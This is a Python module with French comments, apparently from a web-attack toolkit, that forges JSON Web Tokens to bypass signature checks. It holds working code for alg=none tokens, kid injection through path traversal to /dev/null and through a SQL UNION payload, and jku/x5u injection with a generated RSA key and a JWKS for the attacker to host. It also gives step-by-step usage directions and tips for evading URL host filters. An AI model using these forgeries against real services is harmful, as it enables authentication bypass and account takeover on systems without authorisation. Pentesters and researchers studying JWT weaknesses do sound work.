"""Attaques JWT avancées : alg=none, injection d'en-tête jku (JWKS hébergé par
l'attaquant) et injection kid (path traversal / SQLi).

Complète web_tokens.py (HS256, confusion RS256->HS256) avec les attaques qui
font fabriquer au serveur une vérification sous une clé qu'on contrôle.
"""
from __future__ import annotations

import hashlib
import hmac
import json
from base64 import urlsafe_b64decode, urlsafe_b64encode


def _b64e(b: bytes) -> str:
    return urlsafe_b64encode(b).rstrip(b"=").decode()


def _b64d(s: str) -> bytes:
    return urlsafe_b64decode(s + "=" * (-len(s) % 4))


def _seg(obj) -> str:
    if isinstance(obj, (dict, list)):
        raw = json.dumps(obj, separators=(",", ":")).encode()
    elif isinstance(obj, str):
        raw = obj.encode()
    else:
        raw = obj
    return _b64e(raw)


def decode(token: str) -> dict:
    """Décode l'en-tête et le payload d'un JWT (sans vérifier la signature)."""
    parts = token.split(".")
    if len(parts) < 2:
        return {"ok": False, "erreur": "format JWT invalide (attendu header.payload.signature)"}
    try:
        header = json.loads(_b64d(parts[0]))
        payload = json.loads(_b64d(parts[1]))
    except Exception as e:  # noqa: BLE001
        return {"ok": False, "erreur": f"décodage impossible : {e}"}
    return {"ok": True, "header": header, "payload": payload,
            "signature_presente": len(parts) > 2 and bool(parts[2])}


# ── alg: none ──────────────────────────────────────────────────────────────
def alg_none(payload: dict) -> dict:
    """Forge des tokens « alg: none » (signature vide). Une implémentation qui
    accepte « none » valide le token sans signature. On renvoie plusieurs
    casses car certaines libs ne filtrent que « none » en minuscules."""
    tokens = {}
    for alg in ("none", "None", "NONE", "nOnE"):
        header = {"alg": alg, "typ": "JWT"}
        tokens[alg] = f"{_seg(header)}.{_seg(payload)}."
    return {"ok": True, "tokens": tokens,
            "verdict": "Essaie chaque casse. La signature est vide (le token finit par un point)."}


# ── kid injection ──────────────────────────────────────────────────────────
def kid_inject(payload: dict) -> dict:
    """Génère des tokens pour les abus du champ `kid` (identifiant de clé que
    le serveur utilise pour CHOISIR/charger la clé de vérification).

    - path traversal vers un fichier au contenu prévisible (/dev/null => clé
      vide) : on signe en HS256 avec ce contenu ;
    - SQLi dans kid : la requête renvoie une valeur qu'on choisit, utilisée
      comme clé ; on signe avec cette valeur.
    """
    cases = []

    def add(nom, kid, key: bytes, explication):
        header = {"alg": "HS256", "typ": "JWT", "kid": kid}
        signing_input = f"{_seg(header)}.{_seg(payload)}".encode()
        sig = hmac.new(key, signing_input, hashlib.sha256).digest()
        token = signing_input.decode() + "." + _b64e(sig)
        cases.append({"nom": nom, "kid": kid, "cle_hmac": key.decode("latin1") or "(vide)",
                      "token": token, "explication": explication})

    # /dev/null -> contenu vide -> clé HMAC vide
    add("kid -> /dev/null (clé vide)", "../../../../../../dev/null", b"",
        "Le serveur lit /dev/null (vide) comme clé HMAC. Signe avec une clé vide.")
    # fichier statique au contenu connu : exemple avec une chaîne connue
    add("kid -> fichier au contenu connu", "/proc/sys/kernel/randomize_va_space", b"2",
        "Si tu connais le contenu d'un fichier lisible, pointe kid dessus et signe "
        "avec ce contenu (ici exemple : fichier valant « 2 »). Adapte au fichier réel.")
    # SQLi : la requête renvoie 'secretkey'
    add("kid -> SQLi (clé choisie)",
        "nonexistent' UNION SELECT 'secretkey'-- -", b"secretkey",
        "Si kid part dans une requête SQL, force-la à renvoyer une valeur connue "
        "(ici « secretkey »), utilisée comme clé HMAC. Signe avec cette valeur.")
    return {"ok": True, "cas": cases,
            "verdict": "Chaque cas : mets `kid` tel quel dans l'en-tête et le serveur "
                       "vérifiera avec la clé indiquée. Adapte la valeur si besoin."}


# ── jku / x5u : JWKS hébergé par l'attaquant ───────────────────────────────
def jku_inject(payload: dict, attacker_jwks_url: str, header_field: str = "jku") -> dict:
    """Génère une paire de clés RSA, le JWKS à héberger, et un token RS256 dont
    l'en-tête `jku` (ou `x5u`) pointe vers TON JWKS. Un serveur qui va chercher
    la clé à l'URL du token vérifiera avec TA clé publique et acceptera le token.
    """
    try:
        from Crypto.Hash import SHA256
        from Crypto.PublicKey import RSA
        from Crypto.Signature import pkcs1_15
    except ImportError:  # pragma: no cover
        return {"ok": False, "erreur": "pycryptodome requis pour l'injection jku."}

    key = RSA.generate(2048)
    pub = key.publickey()
    kid = "attacker-key-1"

    def _b64u_int(n: int) -> str:
        length = (n.bit_length() + 7) // 8
        return _b64e(n.to_bytes(length, "big"))

    jwk = {"kty": "RSA", "kid": kid, "use": "sig", "alg": "RS256",
           "n": _b64u_int(pub.n), "e": _b64u_int(pub.e)}
    jwks = {"keys": [jwk]}

    header = {"alg": "RS256", "typ": "JWT", "kid": kid, header_field: attacker_jwks_url}
    signing_input = f"{_seg(header)}.{_seg(payload)}".encode()
    sig = pkcs1_15.new(key).sign(SHA256.new(signing_input))
    token = signing_input.decode() + "." + _b64e(sig)

    return {
        "ok": True,
        "token": token,
        "jwks_a_heberger": json.dumps(jwks, indent=2),
        "url_jwks": attacker_jwks_url,
        "champ_entete": header_field,
        "cle_privee_pem": key.export_key().decode(),
        "verdict": (
            f"1) Héberge « jwks_a_heberger » à {attacker_jwks_url}. "
            f"2) Envoie « token ». Le serveur suit l'en-tête {header_field}, récupère "
            "TA clé publique et valide le token. Astuce : si le filtre vérifie l'hôte "
            "de l'URL, essaie @, # ou un chemin ouvert (redirect) sur le domaine autorisé."
        ),
    }
